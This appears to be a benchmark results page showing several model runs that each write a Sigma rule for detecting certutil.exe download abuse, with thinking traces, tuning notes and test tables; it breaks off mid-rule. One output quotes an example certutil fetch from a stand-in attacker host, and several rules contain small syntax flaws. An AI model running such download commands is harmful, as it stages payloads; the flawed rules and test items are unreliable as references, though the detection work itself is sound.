- **Source:** `service: sysmon` scopes this to EID 1. Remove that line if you also ingest `category: process_creation` from other sources (e.g. Wineventlog/Winlogbeat, Atomic Red, Elastic integrations). Command-line capture must be enabled.
- **Escalating fidelity:** raise `level` to `high` and add a companion selection on `Image|startswith: 'C:\Windows\System32\'` / `SysWOW64` vs. everything else — certutil running from `C:\Users\...\AppData\`, `C:\ProgramData\`, or `C:\Temp\` is masquerading and much louder.
- **Companion detections worth pairing:** `certutil -decode` / `-encode` (T1140 base64 payload drop), `certutil -urlcache -split -f *.crt/-ca.cer` chains, and a network-side rule for the same host+process fetching from an uncommon TLD.
- **Enrichment:** join on `ParentImage`/`ParentCommandLine` (winword/excel/w3wp/cmd spawned certutil is the high-risk shape) and on `User` (service accounts running certutil is unusual).
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…- attack.t1140 logsource:   category: process_creation   product: windows   service: sysmon de…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil Downloading File From Remote URL id: 6d…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…c   LOLBin pattern "certutil -urlcache -split -f <url> <outfile>". certutil.ex…` | ✅ |
| 5 | `condition` | `condition: line` | `…- 'go.microsoft.com'   condition: sel_certutil and sel_urlcache and sel_remote_url and sel_split_force and not filter_ms_domains falsepositives:   - Administra` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/   - https://attack.mitre.org/technique…` | ✅ |

</details>

<details><summary>effort off · run 0 · **score 1.00** (all) · 386 tokens · 2.09s</summary>

Output:

````markdown
```yaml
title: Certutil Download via URLCache
id: 8b4e2d7a-1c3f-4a5e-9d6b-0f1e2a3b4c5d
status: stable
description: >
  Detects certutil.exe being used to download files from a remote URL using
  the -urlcache, -split, and -f flags. This is a well-known Living-off-the-Land
  technique employed by adversaries to retrieve payloads or secondary stages
  without invoking a dedicated downloader.
references:
  - https://attack.mitre.org/techniques/T1105/
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
author: Detection Engineering Team
date: 2025-01-01
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.t1140
logsource:
  category: process_creation
  product: windows
service: sysmon
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains|all:
      - '-urlcache'
      - '-f'
  selection_cli_split:
    CommandLine|contains:
      - '-split'
      - '-urlcache'
  filter_url:
    CommandLine|contains: 'http'
  condition: selection_img and (selection_cli or selection_cli_split) and filter_url
falsepositives:
  - Legitimate administrative use of certutil for certificate management or caching
  - Software installation scripts that leverage certutil for file retrieval
level: medium
```
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…- attack.t1140 logsource:   category: process_creation   product: windows service: sysmon dete…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil Download via URLCache id: 8b4e2d7a-1c3f…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…title: Certutil Download via URLCache id: 8b4e2d7a-1c3f-4a5e-9d6b-0f1e2a3b4c5…` | ✅ |
| 5 | `condition` | `condition: line` | `…ommandLine\|contains: 'http'   condition: selection_img and (selection_cli or selection_cli_split) and filter_url falsepositives:   - Legitimate administ…` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/   - https://lolbas-project.github.io/l…` | ✅ |

</details>

<details><summary>effort off · run 1 · **score 1.00** (all) · 347 tokens · 1.88s</summary>

Output:

````markdown
```yaml
title: Certutil Download Via URLCache
id: 8bb7a2a1-4e4f-4a30-9e12-6e1c7b3a5f0e
status: stable
description: >
  Detects certutil.exe being used to download files from a remote URL using
  the -urlcache flag, a common technique for payload retrieval during
  initial access and execution phases.
references:
  - https://attack.mitre.org/techniques/T1105/
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
author: Detection Engineering Team
date: 2025-01-01
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.information_transfer
logsource:
  category: process_creation
  product: windows
detection:
  selection_certutil:
    Image|endswith: '\certutil.exe'
  selection_urlcache:
    CommandLine|contains|all:
      - '-urlcache'
      - '-split'
      - '-f'
  selection_url_keyword:
    CommandLine|contains:
      - 'http://'
      - 'https://'
  condition: selection_certutil and selection_urlcache and selection_url_keyword
falsepositives:
  - Legitimate administrative use of certutil to download or cache certificates
    from internal CRL/OCSP distribution points.
  - Software update scripts that invoke certutil for file retrieval.
level: medium
```
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…rmation_transfer logsource:   category: process_creation   product: windows detection:   selecti…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil Download Via URLCache id: 8bb7a2a1-4e4f…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…title: Certutil Download Via URLCache id: 8bb7a2a1-4e4f-4a30-9e12-6e1c7b3a5f0…` | ✅ |
| 5 | `condition` | `condition: line` | `…http://'       - 'https://'   condition: selection_certutil and selection_urlcache and selection_url_keyword falsepositives:   - Legitimate administ…` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/   - https://lolbas-project.github.io/l…` | ✅ |

</details>

## M5 Max 128GB (oQ4e)

#### effort low · run 0 · **score 1.00** (all) · 558 tokens · 3.45s

<details><summary>Model thinking (207 chars)</summary>

````text
Write a Sigma rule.

Note certutil args: -urlcache -split -f http://... Provide detection with selection containing -urlcache and maybe -decode/-encode. Keep it focused on download.

Use a single code block.
````

</details>

Output:

````markdown
```yaml
title: Certutil.exe Downloading Files via URL Cache
id: 8f5c1a2e-4b7d-4c9a-9e1f-6d2b3a7c5e10
status: stable
description: >
  Detects certutil.exe being used to download files from a remote URL using
  the -urlcache (or -verifyctl/-generate* ) style arguments, typically combined
  with -split and -f. This is one of the most common "living off the land"
  techniques used to fetch a second-stage payload.
references:
  - https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/certutil
  - https://attack.mitre.org/techniques/T1105/
author: Detection Engineering
date: 2024-06-01
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.ingress_tool_transfer
  - attack.t1140
  - attack.defense_evasion
  - attack.t1027
logsource:
  category: process_creation
  product: windows
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_url:
    CommandLine|contains|all:
      - '-urlcache'
      - '-f'
    CommandLine|contains:
      - 'http://'
      - 'https://'
      - 'ftp://'
  selection_urlcache_only:
    CommandLine|contains:
      - '-urlcache'
      - '-verifyctl'
      - '-generate'
  filter_help:
    CommandLine|contains:
      - '-?'
      - '-dump'
      - '-ping'
      - '-store'
      - '-view'
      - '-verifypdb'
  condition: (selection_img and selection_url) or (selection_img and selection_urlcache_only and not filter_help)
falsepositives:
  - Legitimate certificate retrieval, CRL/OCSP checks, or Windows Update activity
  - Administrative scripts downloading certificates or tools via certutil
  - Software installers or third-party agents invoking certutil for downloads
level: medium
```
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…- attack.t1027 logsource:   category: process_creation   product: windows detection:   selecti…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil.exe Downloading Files via URL Cache id:…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…rom a remote URL using   the -urlcache (or -verifyctl/-generate* ) style argum…` | ✅ |
| 5 | `condition` | `condition: line` | `…-view'       - '-verifypdb'   condition: (selection_img and selection_url) or (selection_img and selection_urlcache_only and not filter_help) falsepositives:  ` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/ author: Detection Engineering date: 20…` | ✅ |

<details><summary>effort low · run 1 · **score 1.00** (all) · 607 tokens · 3.9s</summary>

Output:

````markdown
```yaml
title: Certutil.exe Downloading Files via URL Cache
id: 8f2c1d64-5b7a-4e19-9c3f-6a1d0e7b4c21
status: stable
description: >
  Detects certutil.exe used with -urlcache (or -urlcache -split -f) to fetch
  content over HTTP/HTTPS/FTP, a common LOLBin technique for staging payloads
  and bypassing network egress restrictions.
references:
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
author: Detection Engineering
date: 2024-11-05
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.defense_evasion
  - attack.t1140
  - attack.ingress_tool_transfer
logsource:
  category: process_creation
  product: windows
service: sysmon
detection:
  selection_image:
    Image|endswith: '\certutil.exe'
  selection_urlcache:
    CommandLine|contains:
      - '-urlcache'
      - '-urlcache'
      - '/urlcache'
      - '-URLCache'
  selection_split:
    CommandLine|contains:
      - '-split'
      - '/split'
      - '-f '
  selection_url:
    CommandLine|contains:
      - 'http://'
      - 'https://'
      - 'ftp://'
  condition: selection_image and selection_urlcache and selection_url
  filter_noise:
    CommandLine|contains:
      - '\Microsoft\Windows\UpdateOrchestrator\'
      - '\Windows\SoftwareDistribution\'
      - 'certdb.sst'
      - 'sslcache'
      - '-generate'
      - '-verify'
      - '-dump'
      - '-decode'
      - '-encode'
      - '-hashfile'
      - '-ping'
      - '-storepulse'
falsepositives:
  - Legitimate certificate or CRL downloads by Windows Update, CryptoAPI auto-root
    update, and third-party installers.
  - Administrative or script-based use of certutil for hashing, encoding/decoding,
    or store inspection.
  - Software distribution agents retrieving files from internal HTTP shares.
level: medium
```

Notes on tuning: the `filter_noise` block is optional and best validated against your own baseline — drop it if you want maximum fidelity, or convert it into a separate exclusion list keyed on parent process (`ParentImage`) since certutil spawned by `w3wp.exe` or `powershell.exe` is far more suspicious than one spawned by `TrustedInstaller.exe`.
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…ss_tool_transfer logsource:   category: process_creation   product: windows service: sysmon dete…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil.exe Downloading Files via URL Cache id:…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…tects certutil.exe used with -urlcache (or -urlcache -split -f) to fetch   con…` | ✅ |
| 5 | `condition` | `condition: line` | `…'https://'       - 'ftp://'   condition: selection_image and selection_urlcache and selection_url   filter_noise:     CommandLine\|contain…` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…ttack.command_and_control   - attack.t1105   - attack.defense_evasion   - attack.t…` | ✅ |

</details>

<details><summary>effort high · run 0 · **score 1.00** (all) · 2510 tokens · 14.98s</summary>

<details><summary>Model thinking (4990 chars)</summary>

````text
We need a Sigma rule for certutil.exe abuse. Include title, id, status, description, logsource, detection with condition, falsepositives, level, tags with MITRE ATT&CK.

Let me write a good rule.

Key detection: Image ends with \certutil.exe, and CommandLine contains -urlcache and -split and -f, plus http/https. Also consider -urlcache -f -split variations, and -decode/-encode for file writes. Let's focus on download: urlcache.

I'll write:

```yaml
title: Certutil URL Download
id: 8ea84e5a-...
status: stable/unstable
description: |
  Detects certutil.exe being used to download files from a remote URL...
references:
  - https://...
logsource:
  category: process_creation
  product: windows
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'Certutil.exe'
  selection_cli:
    CommandLine|contains|all:
      - '-urlcache'
      - '-f'
    CommandLine|contains:
      - 'http://'
      - 'https://'
  condition: selection_img and selection_cli
falsepositives:
  - Legitimate admin/scripted certificate downloads (e.g., CRL/AIA fetching, SCCM, Windows updates)
level: medium
tags:
  - attack.initial_access
  - attack.t1189
  - attack.defense_evasion
  - attack.t1140
  - attack.command_and_control
  - attack.t1105
```

Careful: `CommandLine|contains|all` with a list works in Sigma (contains|all with multiple values). Actually the `|contains|all` modifier expects a list of values — yes, that's valid: `|contains|all` with a list. And then a separate `CommandLine|contains` for http in the same selection — two keys with same name in a mapping would be a duplicate key issue in YAML. Better to use a nested structure:

```yaml
  selection_cli:
    CommandLine|contains|all:
      - '-urlcache'
      - '-split'
      - '-f'
```

Hmm, but -split and -f may not always be present. Common pattern: `certutil -urlcache -split -f http://...`. Some use `certutil -urlcache -f http://...`. Let's do two selections:

```yaml
detection:
  selection_certutil:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'Certutil.exe'
  selection_urlcache:
    CommandLine|contains:
      - '-urlcache'
      - '-urlcache '
  selection_url:
    CommandLine|contains:
      - 'http://'
      - 'https://'
  selection_flags:
    CommandLine|contains:
      - '-f'
      - '-split'
  condition: selection_certutil and selection_urlcache and selection_url and selection_flags
```

Hmm, selection_flags with -f or -split — that's a bit loose but fine. Actually maybe make it more precise: require urlcache AND (f or split) AND url. Note `-urlcache` alone often used with `-f`. Let me also add a note about `-verify`? Keep it.

Also note that `CommandLine|contains: '-f'` would match `-f` inside other args, e.g., `-urlcache`? No. But it could match "-f" in a path like "C:\foo\file.txt" — hmm, "-f" substring... e.g. `certutil.exe -urlcache -split -f http://x/y -f`? A path like "selfile.txt" doesn't contain "-f". But something like `--foo`? Fine. Actually consider `certutil -urlcache -split -f` — good.

Better: use `|contains` with ' -f ' maybe? But at end of command line there's no trailing space. Let's keep simple with a comment.

Also add `ParentImage`? Not necessary.

Also should handle `Image|contains: '\certutil.exe'`? endswith is fine.

Also add correlation for the -decode/-encode? The prompt asks specifically for download. I could add an optional secondary detection for `-urlcache` variants and mention in description.

Let me produce a clean single code block with a brief explanation before/after. The user asked for one code block. I'll give the rule plus short notes.

Add `id` as a UUID-ish. Use something like `f0b7c4a1-9d3e-4c6b-8f2a-1e5d7c9b0a42`.

Also include `references`, `author`, `date`, `modified`, `version`? Optional but nice. The user listed required fields; extras are fine.

Also add tags: attack.t1105 (Ingress Tool Transfer), attack.t1140 (Deobfuscate/Decode Files or Information), attack.t1197 (BITS Jobs)? Not BITS. Also `attack.t1105` under CTA. Also `attack.defense_evasion` for t1140. Also could tag `attack.execution`? Certutil download is ingress tool transfer → CTA t1105. Some tag `attack.t1197` for BITS. I'll include t1105, t1140, and maybe t1132? no.

Level: medium (or low-medium). falsepositives: Windows CRL/AIA fetching, certificate enrollment, admin download scripts, update/patch scripts, third-party tools.

Also add filter for common FP: `certutil -generateSSTFromWU`? That's not urlcache. Maybe add a filter for `-ping`? Not needed.

Let me write the final rule.

Also mention `-urlcache` requires the `-split -f` for download to a file. And note about `certutil -urlcache -f -split` order independence — Sigma contains handles that.

I'll write it.

Maybe also add a `filter` for known benign command lines like `certutil.exe -urlcache -split -f http://crl.microsoft.com/...`. Could include as `filter_microsoft_crl` with CommandLine|contains 'crl.microsoft.com'. Nice touch.

Final answer.
````

</details>

Output:

````markdown
## Sigma rule — certutil.exe download abuse

```yaml
title: Certutil URL Download Via Urlcache
id: 3f9c1d7a-6b42-4e08-9c5f-2a7d81e4b6c3
status: stable
description: |
  Detects certutil.exe being abused to download a remote file to disk using the
  "-urlcache" option, typically combined with "-split -f" (e.g.
  "certutil -urlcache -split -f http://attacker.example/payload.exe C:\Windows\Temp\p.exe").
  Certutil is a signed Windows binary (Living-off-the-Land) commonly used by
  attackers for ingress tool transfer, and the same binary also supports
  base64 decode/encode (-decode/-encode) and certificate store tricks.
references:
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
  - https://attack.mitre.org/techniques/T1105/
  - https://attack.mitre.org/techniques/T1140/
author: Detection Engineering (SOC)
date: 2024-11-14
modified: 2024-11-14
logsource:
  category: process_creation
  product: windows
detection:
  # --- Target process: certutil.exe (path or PE original name) ---------------
  selection_certutil:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'Certutil.exe'
  # --- Core abuse indicator: -urlcache --------------------------------------
  selection_urlcache:
    CommandLine|contains:
      - '-urlcache'
      - '-URLCache'
  # --- Remote source: http/https (also covers \\ share-less web fetches) -----
  selection_url:
    CommandLine|contains:
      - 'http://'
      - 'https://'
      - 'ftp://'
  # --- Optional write-to-disk flags (order independent) ---------------------
  selection_write_flags:
    CommandLine|contains:
      - '-split'
      - ' -f '
      - '-f '
  # --- Benign noise filter --------------------------------------------------
  filter_benign_crl:
    CommandLine|contains:
      - 'crl.microsoft.com'
      - 'cert.int-x3.letsencrypt.org'
      - 'www.digicert.com'
      - 'pki.goog'
  condition: selection_certutil and selection_urlcache and selection_url and selection_write_flags and not filter_benign_crl
falsepositives:
  - Windows certificate chain / CRL / AIA fetching performed by certutil or scripts
  - Certificate enrollment, PKI and ADCS administration tasks
  - Software update, provisioning or patch scripts that fetch files via certutil
  - Third-party installers or management tooling (SCCM/Intune wrappers) invoking certutil
level: medium
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.defense_evasion
  - attack.t1140
  - attack.execution
  - attack.t1218
  - car.2021-04-002
```

### Notes for tuning / deployment

- **Why `-urlcache` is the anchor:** it is the only certutil switch that performs a network fetch, so it gives high signal with almost no extra context. `-split -f` are the flags that force a chunked download to a file, hence `selection_write_flags` — keep it in the rule for precision, or drop it from `condition` if you want to catch bare `certutil -urlcache http://...` probes.
- **Field coverage:** works with any `process_creation` source (Sysmon EID 1, Winlogon `4688` with command-line auditing, Elastic, CrowdStrike, etc.). `OriginalFileName` covers cases where `Image` is truncated or renamed.
- **Case sensitivity:** Sigma's `contains` is case-insensitive in most backends, but the explicit `-URLCache` variant is included for backends that are case-sensitive (e.g. some Elasticsearch/Lucene implementations).
- **Companion rules worth writing next:**
  - `certutil -decode` / `-encode` (base64 payload staging → T1140 / T1027)
  - `certutil -verify` / `-store` abuse and `certutil -generateSSTFromWU`
  - Parent/child anomaly: `certutil.exe` spawned by `wmic.exe`, `powershell.exe`, `winword.exe`, `excel.exe` (elevate level to `high`)
- **Escalation idea:** join on `ParentImage` and on the destination path (`C:\Users\*\AppData\`, `C:\ProgramData\`, `C:\Windows\Temp\`) to promote the level from `medium` to `high`.
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…fied: 2024-11-14 logsource:   category: process_creation   product: windows detection:   # --- T…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil URL Download Via Urlcache id: 3f9c1d7a-…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…le: Certutil URL Download Via Urlcache id: 3f9c1d7a-6b42-4e08-9c5f-2a7d81e4b6c…` | ✅ |
| 5 | `condition` | `condition: line` | `…ert.com'       - 'pki.goog'   condition: selection_certutil and selection_urlcache and selection_url and selection_write_flags and not filter_benign_crl falsep` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/   - https://attack.mitre.org/technique…` | ✅ |

</details>

<details><summary>effort high · run 1 · **score 1.00** (all) · 3107 tokens · 18.07s</summary>

<details><summary>Model thinking (7861 chars)</summary>

````text
We need a Sigma rule detecting certutil.exe abuse for downloads. Include title, id, status, description, logsource, detection with condition, falsepositives, level, tags with MITRE ATT&CK.

Let me write a good rule. Use `selection` with Image|endswith '\certutil.exe' and CommandLine|contains for urlcache and -f and http. Also maybe add a broader variant. Let's include a filter for common false positives? Keep it reasonably simple but robust.

Sigma fields: `category: process_creation`, `product: windows`, `service: sysmon` maybe. Use `detection:` with `selection_certutil_download` and condition.

Include `tags` with attack: ttd, e.g. `attack.t1105` (Ingress Tool Transfer), `attack.t1140`? certutil -decode for base64 decode. MITRE: T1105 Ingress Tool Transfer is main; also T1197 BITS? no. Certutil is also LOLBin for T1140 (Deobfuscate/Decode Files or Information) via -decode. And T1105 for download.

Let me write:

```yaml
title: Certutil.exe Download via URLCache
id: 8f4b1c4e-2f6a-4c31-9d0b-7a5e2f9c1d10
status: stable  (or test)
description: |
  Detects certutil.exe being used to download files from a remote URL using the
  -urlcache -split -f switches...
references:
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
author:
date: 
logsource:
  category: process_creation
  product: windows
detection:
  selection_image:
    Image|endswith: '\certutil.exe'
  selection_urlcache:
    CommandLine|contains:
      - '-urlcache'
      - '/urlcache'  # hmm certutil uses single dash typically; also 'urlcache' without dash
  selection_remote:
    CommandLine|contains:
      - 'http://'
      - 'https://'
      - 'ftp://'
  filter_certutil_help:  # certutil -? or -dump
  condition: selection_image and selection_urlcache and selection_remote
falsepositives:
  - Administrative downloads / CRL fetching (e.g., -urlcache -ping or -verify)
  - Software update scripts fetching certificates
level: medium  (or high)
tags:
  - attack.initial_access
  - attack.command_and_control
  - attack.t1105
  - car.2013-08-001? 
```

Note: `CommandLine|contains` with a list — Sigma allows list of values as OR for the same field? Actually in Sigma, multiple values in a list under the same key are OR'ed. Yes, that's valid Sigma (list of strings = OR). Good.

Careful about `CommandLine|contains` case-insensitivity: Sigma default is case-sensitive contains unless `|contains|all`. Actually Sigma's `contains` modifier is case-insensitive by default in most parsers? In Sigma spec, the `contains` modifier is case-insensitive by default (there's `contains|wildcards`, etc.). Hmm — Sigma spec: `contains` = case-insensitive substring match; `contains|all` requires all values. To be safe, mention that. Actually the Sigma spec says: `contains` — "Case-insensitive substring match" ... Let me recall: In the Sigma spec (v0.1), modifiers include `contains` (case-insensitive substring), `contains|all`, `contains|wildcards`, `startswith`, `endswith`, `base64offset`, `re`. Case sensitivity: Sigma's default for `contains` is case-insensitive? The spec table says:

| `contains` | Case-insensitive substring match |
| `contains\|all` | Case-insensitive substring match, all values must match |
| `contains\|wildcards` | ...

Hmm, I believe there's a note that case-insensitivity is the default and can be forced with... Actually I recall the Sigma spec mentions "case-sensitive" variants via `|contains` being case-insensitive and there's no explicit case-sensitive option; some backends handle it. Let me just note it in a comment.

Also add a second selection for `-decode`/`-encode` maybe as separate detection? The prompt asks specifically for download. I could include an additional broader option but keep it focused. I'll add a `filter` for benign CRL checks maybe.

I'll provide the rule in one code block, plus brief notes after. The prompt says "one code block" — so keep the YAML in a single block. Notes outside are fine.

Let me craft the id as a UUID-ish. Use a plausible UUID v4.

Also include `related`? Not needed.

Let me write final:

```yaml
title: Suspicious Certutil URLCache File Download
id: 4d9f8b2a-6c31-4e77-9f5a-0b2c8e7d1a55
status: stable
description: >
  Detects certutil.exe being used to download a file from a remote location via
  the "-urlcache -split -f <url>" pattern, a common LOLBin technique for pulling
  payloads, second-stage tools, or C2 artifacts onto a Windows host. Certutil is a
  signed Microsoft certificate utility that is frequently abused to bypass
  application allowlisting and network proxies.
references:
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
  - https://attack.mitre.org/techniques/T1105/
author: Jane Doe (SOC Detection Engineering)
date: 2024-05-14
logsource:
  category: process_creation
  product: windows
detection:
  selection_image:
    Image|endswith: '\certutil.exe'
  selection_urlcache:
    CommandLine|contains:
      - 'urlcache'
  selection_remote_source:
    CommandLine|contains:
      - 'http://'
      - 'https://'
      - 'ftp://'
      - '\\\\'
  filter_benign:
    CommandLine|contains:
      - 'generate'
      - 'verify'
      - '-dump'
      - '?'
  condition: selection_image and selection_urlcache and selection_remote_source and not filter_benign
falsepositives:
  - Windows/AD automatic CRL or AIA fetching (certutil -urlcache -ping / -ping)
  - Admin or update scripts downloading certificates, OCSP responses, or CAB files
  - Third-party installers (Java, .NET, antivirus) using certutil to fetch updates
level: medium
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.t1197  # no, BITS jobs... skip
  - attack.defense_evasion
  - attack.t1027? no
  - car.2013-08-001? skip
```

Hmm, `filter_benign` with '?' — certutil help. Actually '?' might be too aggressive? `certutil -urlcache` with `-?`... unlikely. Keep but maybe drop. Also `-ping` for CRL checks — `-urlcache -ping` is used to check CRL? Actually `certutil -urlcache -ping http://...`? Hmm, `certutil -ping` is a separate subcommand. `-urlcache -ping` isn't typical. Let's use `-verify`, `-dump`, `-ping`, `-urlcache -f` combos.

Actually careful: filter with `generate` — `certutil -generateSARIF`? Not relevant. Keep filter minimal: `-dump`, `-verify`, `-ping`, `-decode`? No, -decode is a separate abuse (T1140). Hmm, but `-decode` doesn't download.

I'll keep the filter for CRL/ping and dump. Also add a note that `-ping`/`-verify` variants can be filtered.

Also consider adding `ParentImage` detection? Optional.

Also note about case-insensitivity and about `-urlcache` vs `/urlcache`.

Maybe include a second detection block for `-decode` as an optional extension in notes, not in the rule. Or I could include both in one rule with `selection_download or selection_decode`? The prompt asks specifically for download detection. Keep focused but mention extension.

MITRE tags: T1105 Ingress Tool Transfer (tactic: command-and-control... actually T1105 is under Command and Control tactic). Also certutil download is often tagged attack.t1105 and attack.defense_evasion (LOLBin) — but T1218 is for signed binary proxy execution; certutil isn't really T1218. Some tag `attack.t1140` for decode. I'll tag t1105 primarily plus defense_evasion tactic.

Let me finalize with proper YAML formatting. Also note `logsource` could include `service: sysmon`? Better to leave generic with a comment that it maps to Sysmon EID 1 / Winevent Logon? Actually process_creation category. Add comment lines.

Write final answer with the code block and then short notes about field mapping (Sysmon EventID 1, Defender for Endpoint, Elastic common schema), tuning, and pivots.

Let me make sure YAML is valid: `CommandLine|contains:` with list — fine. Keys with `|` are fine in YAML.

One concern: `filter_benign` containing `'?'` — in YAML, quoted so fine.

I'll write it.
````

</details>

Output:

````markdown
```yaml
title: Suspicious Certutil URLCache File Download
id: 4d9f8b2a-6c31-4e77-9f5a-0b2c8e7d1a55
status: stable
description: |
  Detects certutil.exe being used to pull a file from a remote location using the
  classic "-urlcache -split -f <url>" pattern. Certutil.exe is a Microsoft-signed
  certificate utility that is heavily abused as a LOLBin to download payloads,
  second-stage tooling, or C2 artifacts while blending into normal Windows
  certificate/CRL traffic and bypassing application allowlisting.
references:
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
  - https://attack.mitre.org/techniques/T1105/
author: Jane Doe (SOC Detection Engineering)
date: 2024-05-14
modified: 2024-05-14
logsource:
  category: process_creation
  product: windows
  # Sysmon EID 1, Windows Security 4688 (with command line auditing),
  # Defender for Endpoint / Elastic "process" events all map here.
detection:
  selection_image:
    Image|endswith: '\certutil.exe'
  selection_urlcache:
    CommandLine|contains:
      - 'urlcache'
  selection_remote_source:
    CommandLine|contains:
      - 'http://'
      - 'https://'
      - 'ftp://'
      - '\\\\'
  filter_benign:
    CommandLine|contains:
      - '-dump'
      - '-verify'
      - '-ping'
      - '-? '
  condition: selection_image and selection_urlcache and selection_remote_source and not filter_benign
falsepositives:
  - Windows / AD automatic CRL and AIA fetching by certutil (certificate chain validation)
  - Administrators or patch scripts downloading certificates, CAB files, or OCSP responses
  - Third-party installers and updaters (Java, .NET, AV agents) invoking certutil for downloads
  - SCCM / DSC / GPO scripts using certutil as a generic file transfer tool
level: medium
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.defense_evasion
  - attack.t1140
  - car.2013-08-001
```

**Notes for the engineer**

- **Field mapping:** `Image` / `CommandLine` are the Sysmon-style names. For Elastic common schema use `process.name` / `process.command_line`; for Defender for Endpoint use `ProcessName` / `ProcessCommandLine` (add `|endswith: 'certutil.exe'` since the path may be quoted).
- **Case handling:** `contains` is case-insensitive in most Sigma backends, which is intentional — attackers write `-URLCACHE`, `-UrlCache`, etc. If your backend is case-sensitive, add the uppercase variants or use a regex: `CommandLine|re: '(?i)-urlcache'`.
- **Switch variants:** matching only on `urlcache` (rather than `-urlcache`) also catches `-urlcache -split -f` with odd spacing and `/urlcache`-style parsing quirks; `-split` and `-f` are deliberately *not* required, since `-urlcache -f` alone is common.
- **Companion rules worth writing:**
  - `certutil -decode` / `-encode` → base64 payload drop (T1140, Defense Evasion).
  - `certutil` spawned by `wscript`, `mshta`, `powershell`, `excel`, `winword`, or `cmd` from a user-writable path → escalate to `high`/`critical`.
  - `certutil` writing to `C:\Users\...\AppData`, `C:\ProgramData`, or `C:\Temp` → strong signal.
- **Tuning:** if CRL fetching is noisy, pivot the false-positive filter on `ParentImage` (`\certsrv.exe`, `\svchost.exe`, `\lsass.exe`) or add a whitelist of known-good destination URLs/domains rather than loosening the `urlcache` match.
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…fied: 2024-05-14 logsource:   category: process_creation   product: windows   # Sysmon EID 1, Wi…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Suspicious Certutil URLCache File Download id: 4d9f8b2a-6c3…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…title: Suspicious Certutil URLCache File Download id: 4d9f8b2a-6c31-4e77-9f…` | ✅ |
| 5 | `condition` | `condition: line` | `…- '-ping'       - '-? '   condition: selection_image and selection_urlcache and selection_remote_source and not filter_benign falsepositives:   - Windows / AD ` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/ author: Jane Doe (SOC Detection Engine…` | ✅ |

</details>

<details><summary>effort off · run 0 · **score 1.00** (all) · 772 tokens · 4.6s</summary>

Output:

````markdown
```yaml
title: Certutil Download via URL Cache
id: 8a3f1b2c-4d5e-6f7a-8b9c-0d1e2f3a4b5c
status: stable
description: >
  Detects certutil.exe being used to download files from a remote URL using the
  -urlcache, -split, and -f flags. This is a common Living-off-the-Land (LOLBins)
  technique used by adversaries to retrieve payloads, second-stage malware, or
  additional tools without dropping a custom downloader.
references:
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
